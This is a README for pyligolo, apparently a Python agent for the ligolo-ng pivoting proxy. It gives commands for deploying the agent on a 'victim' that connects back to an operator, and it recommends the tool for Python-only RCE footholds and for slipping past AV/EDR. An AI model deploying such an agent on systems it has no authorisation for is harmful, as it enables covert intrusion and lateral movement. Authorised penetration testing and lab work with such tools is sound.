# pyligolo

Pure-python agent for [ligolo-ng](https://github.com/nicocha30/ligolo-ng) **v0.9.3**.

Protocol-compatible with the stock `ligolo-proxy` (TLS → yamux → msgpack envelopes).
Runs anywhere a `python3` interpreter runs. **No Go binary to drop.**

> pyligolo is an *independent* reimplementation of the agent side of the ligolo-ng
> protocol. It is not affiliated with or endorsed by upstream. Same licence applies
> (AGPL-3.0). All credit for ligolo-ng itself to [@nicocha30](https://github.com/nicocha30).
> See [`NOTICE`](NOTICE).

## When to use it

| Situation | Use this | Use upstream Go agent |
|---|---|---|
| Python-only RCE (SSTI, pickle, Jupyter, compromised web app) | ✅ pyligolo | ❌ (no writable+exec FS) |
| AV/EDR eating the Go agent binary | ✅ pyligolo | ❌ (detected) |
| Minimal container (`python3` only, no Go runtime) | ✅ pyligolo | ❌ |
| Normal Linux/Windows pivot | fine | preferred (faster, battle-tested) |

**Not for exam-day tailscale environments.** When tailscale is the lab access
path, *any* ligolo tun (ours or upstream's) fights `tailscale0` for routes.
Use a SOCKS-based pivot there, not ligolo.

## Install

```bash
pip install pyligolo        # once published; for now: pip install git+https://github.com/Ch0mpaa/pyligolo
# optional: for richer interface enumeration on InfoReply
pip install 'pyligolo[netifaces]'
```

## Deploy on a victim

```bash
# Option 1: pip is available
pip install pyligolo
python3 -m pyligolo --connect <your_ip>:11601 --ignore-cert

# Option 2: drop the source tree, run in-place (needs msgpack)
python3 -m pyligolo --connect <your_ip>:11601 --ignore-cert
```

Flags mirror the upstream agent: `-connect host:port`, `-ignore-cert`,
`-accept-fingerprint HEX`, `-retry`, `-no-reconnect`.

## Operator side (unchanged)

Run the stock `ligolo-proxy` from upstream. pyligolo registers as a normal
session (`session` command in the proxy TUI shows it as `user@host`), and the
proxy's tun interface + `start` / `start_all` commands route lab subnets as
usual.

```bash
# operator box
./proxy -selfcert -laddr 0.0.0.0:11601
# (pyligolo joins → session appears → start the tun as usual)
```

## What's implemented (v0.9.3 compatible)

- ✅ TLS transport, `-ignore-cert` and `-accept-fingerprint` modes
- ✅ yamux server session (hashicorp/yamux v0.1.0 protocol subset)
  - DATA, WINDOW_UPDATE, PING, GOAWAY frames
  - SYN / ACK / FIN / RST flags
  - stream-open via DATA+SYN *and* WINDOW_UPDATE+SYN
  - 16 MiB stream window (matches upstream config)
- ✅ msgpack map-mode envelopes (shamaton/msgpack wire format)
- ✅ `InfoRequest` → `InfoReply` (agent name, interfaces, session id)
- ✅ `ConnectRequest` (TCP, v4 + v6) → dial + relay
- ✅ `HostPingRequest` → smart ping
- ✅ `AgentKill` → exit
- ✅ retry + reconnect

## Not implemented yet (v1)

- `Listener*` (reverse port-forward pattern)
- `FramedUDP` (UDP ASSOCIATE over the data stream)
- SOCKS/HTTP proxy chaining on the agent side
- Websocket transport
- Single-file "no-pip" dropper (vendored minimal msgpack)

## Build / test

```bash
# compile
python3 -m py_compile pyligolo/*.py

# integration test: start upstream proxy, run agent
./proxy -selfcert -laddr 127.0.0.1:11601 &
python3 -m pyligolo --connect 127.0.0.1:11601 --ignore-cert
# → proxy logs: "Agent joined. id=... name=user@host"
```

## Licence

AGPL-3.0-or-later. See [`LICENSE`](LICENSE) and [`NOTICE`](NOTICE).
